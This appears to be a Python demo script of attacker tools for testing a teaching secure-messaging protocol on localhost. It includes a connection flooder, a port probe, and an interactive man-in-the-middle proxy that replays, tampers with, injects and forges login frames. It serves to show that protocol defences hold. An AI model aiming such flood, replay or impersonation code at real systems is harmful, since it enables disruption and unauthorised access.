#!/usr/bin/env python3
"""
Demo attacker tools 

  python attacker.py flood --port 54321 [--count 40] [--rate 30]
        Junk connections to an endpoint. trigger for  migration.

  python attacker.py probe --port 54321
        Does anything still answer on this port? 

  python attacker.py mitm --listen 6001 --target 5001
        A man-in-the-middle on the wire: everything between the two ends passes through it.
        It can observe, replay, modify and inject. Type commands in its console:

          r [fwd|back]     replay the last frame seen in that direction (default: both)
          t [fwd|back]     modify the next frame in that direction (one flipped character)
          j [fwd|back] [N] inject N lines of junk toward that direction's receiver (default: fwd, 5)
          h                replay the captured LOGIN handshake in a new connection to the target (server)
          i                impersonate the captured user with a forged signature (target must be the server)
          s                statistics: how many frames crossed in each direction, and how long ago
          q                quit

        fwd = from whoever connects to the proxy toward the target, back = the reverse.
"""
import argparse
import base64
import json
import os
import socket
import threading
import time

HOST = "127.0.0.1"


def out(*args):
    print(*args, flush=True)


# flood / probe

def flood(port, count, rate):
    accepted = refused = 0
    for _ in range(count):
        try:
            c = socket.create_connection((HOST, port), timeout=1)
            c.sendall(b"junk from the attacker\n")
            c.close()
            accepted += 1
        except OSError:
            refused += 1
        time.sleep(1.0 / rate)
    out(f"[attacker] sent {count} junk connections to {HOST}:{port} (~{rate}/s): {accepted} accepted, {refused} refused")


def probe(port):
    try:
        socket.create_connection((HOST, port), timeout=1).close()
        out(f"[attacker] probe {HOST}:{port}: something is still listening")
    except OSError:
        out(f"[attacker] probe {HOST}:{port}: connection REFUSED, nothing answers here any more")


# man in the middle

class Mitm:
    def __init__(self, listenPort, targetPort):
        self.listenPort = listenPort
        self.targetPort = targetPort
        self.lock = threading.Lock()
        self.last = {"fwd": None, "back": None}        # (receiving socket, frame bytes)
        self.tamperNext = {"fwd": False, "back": False}
        self.count = {"fwd": 0, "back": 0}
        self.lastSeen = {"fwd": None, "back": None}
        self.loginLine = None
        self.loginObj = None

    def serve(self):
        ls = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        if os.name != "nt":
            ls.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        ls.bind((HOST, self.listenPort))
        ls.listen(16)
        out(f"[proxy] listening on {self.listenPort}, forwarding to {self.targetPort}. Commands: r t j h i s q")
        while True:
            c, _ = ls.accept()
            threading.Thread(target=self.handle, args=(c,), daemon=True).start()

    def handle(self, client):
        try:
            target = socket.create_connection((HOST, self.targetPort), timeout=3)
            target.settimeout(None)
        except OSError:
            client.close()
            return
        threading.Thread(target=self.pump, args=(client, target, "fwd"), daemon=True).start()
        threading.Thread(target=self.pump, args=(target, client, "back"), daemon=True).start()

    def pump(self, src, dst, d):
        buf = b""
        try:
            while True:
                chunk = src.recv(65536)
                if not chunk:
                    break
                modified = False
                with self.lock:
                    if self.tamperNext[d] and b'"payload": "' in chunk:
                        chunk = self.flip(chunk)
                        self.tamperNext[d] = False
                        modified = True
                dst.sendall(chunk)
                buf += chunk
                while b"\n" in buf:
                    line, buf = buf.split(b"\n", 1)
                    self.describe(line, d, dst, modified)
        except OSError:
            pass
        finally:
            for s in (src, dst):
                try:
                    s.shutdown(socket.SHUT_RDWR)
                except OSError:
                    pass
                s.close()

    @staticmethod
    def flip(chunk):
        key = b'"payload": "'
        i = chunk.index(key) + len(key)
        new = b"B" if chunk[i:i + 1] != b"B" else b"C"
        return chunk[:i] + new + chunk[i + 1:]

    def describe(self, line, d, dst, modified):
        arrow = "-->" if d == "fwd" else "<--"
        try:
            obj = json.loads(line)
        except ValueError:
            obj = None
        if isinstance(obj, dict) and "tag" in obj and "payload" in obj:
            with self.lock:
                self.last[d] = (dst, line + b"\n")
                self.count[d] += 1
                self.lastSeen[d] = time.time()
            out(f"[proxy {arrow}] frame type={obj.get('type')} seq={obj.get('seq')} sender={obj.get('sender')} "
                f"payload={str(obj.get('payload'))[:30]}... (ciphertext, unreadable) tag={str(obj.get('tag'))[:10]}..."
                + ("   <-- MODIFIED by the proxy" if modified else ""))
        elif isinstance(obj, dict) and "signature" in obj and "challenge" in obj:
            self.loginLine = line + b"\n"
            self.loginObj = obj
            out(f"[proxy {arrow}] captured LOGIN handshake from '{obj.get('sender')}': signed, contains the server's challenge {str(obj['challenge'])[:10]}...")
        elif isinstance(obj, dict) and "signature" in obj and "pubDH" in obj:
            out(f"[proxy {arrow}] observed signed key-exchange hello from '{obj.get('name')}' (signed DH public value, session {str(obj.get('session'))[:8]}...)")
        elif d == "back":
            out(f"[proxy {arrow}] server hello: challenge + DH public value (nothing secret in it)")
        else:
            out(f"[proxy {arrow}] other data: {line[:50]!r}")

    # attacks triggered from the console
    def replay(self, d):
        with self.lock:
            item = self.last[d]
        if item is None:
            out(f"[proxy] nothing captured yet in direction {d}")
            return
        dst, line = item
        try:
            dst.sendall(line)
            obj = json.loads(line)
            out(f"[proxy] REPLAYED the last {d} frame (type={obj.get('type')} seq={obj.get('seq')}) to the receiver")
        except OSError:
            out("[proxy] could not replay: that connection is closed")

    def junk(self, d, n):
        with self.lock:
            item = self.last[d]
        if item is None:
            out(f"[proxy] no connection seen yet in direction {d}")
            return
        try:
            for _ in range(n):
                item[0].sendall(b"junk injected by the attacker\n")
                time.sleep(0.05)
            out(f"[proxy] injected {n} junk lines toward the {d} receiver")
        except OSError:
            out("[proxy] could not inject: that connection is closed")

    def replayLogin(self):
        if self.loginLine is None:
            out("[proxy] no login handshake captured yet (let a client log in through this proxy)")
            return
        try:
            s = socket.create_connection((HOST, self.targetPort), timeout=3)
            s.settimeout(3)
            s.recv(1024)                       # the server's new challenge: different from the captured one
            s.sendall(self.loginLine)          #old validly signed handshake
            try:
                resp = s.recv(4096)
            except OSError:
                resp = b""
            s.close()
            if resp:
                out(f"[proxy] replayed login: the server ANSWERED ({len(resp)} bytes): the replay worked!")
            else:
                out("[proxy] replayed login: server closed the connection, the old handshake was rejected")
        except OSError as e:
            out(f"[proxy] replayed login failed: {e}")

    def impersonate(self):
        if self.loginObj is None:
            out("[proxy] no login captured yet")
            return
        victim = self.loginObj["sender"]
        try:
            s = socket.create_connection((HOST, self.targetPort), timeout=3)
            s.settimeout(3)
            nonce = int(s.recv(1024).decode())  # answer current challenge, but without victim's private key
            forged = {"sender": victim, "port": self.loginObj["port"], "pubDH": self.loginObj["pubDH"],
                      "challenge": nonce, "signature": base64.b64encode(os.urandom(256)).decode()}
            s.sendall(json.dumps(forged).encode() + b"\n")
            try:
                resp = s.recv(4096)
            except OSError:
                resp = b""
            s.close()
            if resp:
                out(f"[proxy] impersonation of '{victim}': the server ANSWERED, the forgery worked")
            else:
                out(f"[proxy] impersonation of '{victim}' with a forged signature: server closed the connection, rejected")
        except (OSError, ValueError) as e:
            out(f"[proxy] impersonation failed: {e}")

    def stats(self):
        now = time.time()
        parts = []
        for d in ("fwd", "back"):
            ago = "never" if self.lastSeen[d] is None else f"{now - self.lastSeen[d]:.1f}s ago"
            parts.append(f"{d}: {self.count[d]} frames (last {ago})")
        out("[proxy] stats: " + ", ".join(parts))

    def console(self):
        while True:
            try:
                line = input()
            except EOFError:
                threading.Event().wait()
            parts = line.split()
            if not parts:
                continue
            cmd, args = parts[0].lower(), parts[1:]
            d = args[0] if args and args[0] in ("fwd", "back") else None
            if cmd == "r":
                for x in ([d] if d else ["fwd", "back"]):
                    self.replay(x)
            elif cmd == "t":
                for x in ([d] if d else ["fwd", "back"]):
                    with self.lock:
                        self.tamperNext[x] = True
                out(f"[proxy] the next frame going {d or 'either way'} will be modified")
            elif cmd == "j":
                nums = [a for a in args if a.isdigit()]
                self.junk(d or "fwd", int(nums[0]) if nums else 5)
            elif cmd == "h":
                self.replayLogin()
            elif cmd == "i":
                self.impersonate()
            elif cmd == "s":
                self.stats()
            elif cmd == "q":
                os._exit(0)
            else:
                out("[proxy] commands: r t j h i s q")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="demo attacker tools")
    sub = ap.add_subparsers(dest="mode", required=True)
    f = sub.add_parser("flood")
    f.add_argument("--port", type=int, required=True)
    f.add_argument("--count", type=int, default=40)
    f.add_argument("--rate", type=float, default=30)
    p = sub.add_parser("probe")
    p.add_argument("--port", type=int, required=True)
    m = sub.add_parser("mitm")
    m.add_argument("--listen", type=int, required=True)
    m.add_argument("--target", type=int, required=True)
    a = ap.parse_args()

    if a.mode == "flood":
        flood(a.port, a.count, a.rate)
    elif a.mode == "probe":
        probe(a.port)
    else:
        proxy = Mitm(a.listen, a.target)
        threading.Thread(target=proxy.serve, daemon=True).start()
        proxy.console()